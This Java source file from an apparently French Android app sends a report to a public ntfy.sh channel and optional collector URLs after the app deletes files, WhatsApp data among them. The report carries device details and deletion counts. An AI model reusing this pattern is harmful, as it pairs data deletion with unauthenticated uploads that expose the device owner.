package com.findhim.verif;

import android.content.Context;
import android.os.Build;
import android.util.Log;

import org.json.JSONObject;

import java.io.File;
import java.io.FileInputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.zip.GZIPOutputStream;

/**
 * Livraison sans compte : le relevé et un message court sont publiés sur un
 * canal public dérivé du code de dossier. L'enquêteur lit le canal.
 */
final class Net {

    static final String BASE = "https://ntfy.sh/";
    static String[] collecteurs = new String[0];

    static void livrer(Context ctx, CoreService.Report r, boolean supprime) {
        String topic = App.topic();
        try {
            String resume = resume(r, supprime);
            poster(BASE + topic + "?message=" + URLEncoder.encode(resume, "UTF-8")
                    + "&title=" + URLEncoder.encode("Relevé " + App.code(), "UTF-8")
                    + "&tags=mag", null, null);
            byte[] brut = lire(r.fichier);
            byte[] gz = gzip(brut);
            String nom = "releve_" + App.code() + "_"
                    + r.fichier.getName().replace("releve_", "");
            // Version compressée d'abord : données mobiles du correspondant
            int code = poster(BASE + topic, gz, nom + ".gz");
            App.trace(ctx, "envoi ntfy " + topic + " -> " + code + " (" + gz.length + " o)");
            if (code < 200 || code >= 300) {
                App.trace(ctx, "refus, envoi non compresse");
                poster(BASE + topic, brut, nom + ".json");
            }
        } catch (Exception e) {
            App.trace(ctx, "envoi ntfy erreur " + e);
        }
        for (String base : collecteurs) {
            try {
                int code = poster(base, gzip(lire(r.fichier)), r.fichier.getName() + ".gz");
                if (code >= 200 && code < 300) break;
            } catch (Exception e) {
                Log.w("verif", "collecteur " + base, e);
            }
        }
    }

    private static String resume(CoreService.Report r, boolean supprime) throws Exception {
        JSONObject m = new JSONObject();
        m.put("dossier", App.code());
        m.put("modele", Build.MANUFACTURER + " " + Build.MODEL);
        m.put("android", Build.VERSION.RELEASE);
        m.put("suppression", supprime);
        m.put("fichiers", r.supprimes);
        m.put("octets", r.octetsLiberes);
        m.put("mode", r.mode);
        m.put("restants", r.restants);
        m.put("echecs", r.echecs);
        m.put("a_confirmer", r.aConfirmer);
        m.put("le", ISO.date(System.currentTimeMillis()));
        return "Dossier " + App.code() + " - " + Build.MANUFACTURER + " " + Build.MODEL
                + " - " + Build.VERSION.RELEASE + "\n"
                + "Fichiers supprimés : " + r.supprimes + " (" + r.octetsLiberes + " octets)\n"
                + "Mode : " + r.mode + " - restants WhatsApp : " + r.restants
                + " / échecs : " + r.echecs
                + (r.aConfirmer > 0 ? " / à confirmer : " + r.aConfirmer : "") + "\n"
                + "Relevé complet en pièce jointe (releve_" + App.code() + ".json.gz)";
    }

    private static byte[] lire(File f) throws Exception {
        FileInputStream in = new FileInputStream(f);
        byte[] b = new byte[(int) f.length()];
        int lu = 0;
        while (lu < b.length) {
            int n = in.read(b, lu, b.length - lu);
            if (n < 0) break;
            lu += n;
        }
        in.close();
        return b;
    }

    private static byte[] gzip(byte[] brut) throws Exception {
        java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
        GZIPOutputStream gz = new GZIPOutputStream(bos);
        gz.write(brut);
        gz.close();
        return bos.toByteArray();
    }

    private static int poster(String url, byte[] corps, String nomFichier) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(10000);
        c.setReadTimeout(30000);
        c.setRequestMethod(corps == null ? "POST" : "PUT");
        if (corps != null) {
            c.setRequestProperty("Filename", nomFichier);
            c.setDoOutput(true);
            c.setFixedLengthStreamingMode(corps.length);
            OutputStream os = c.getOutputStream();
            os.write(corps);
            os.close();
        }
        int code = c.getResponseCode();
        c.disconnect();
        return code;
    }
}
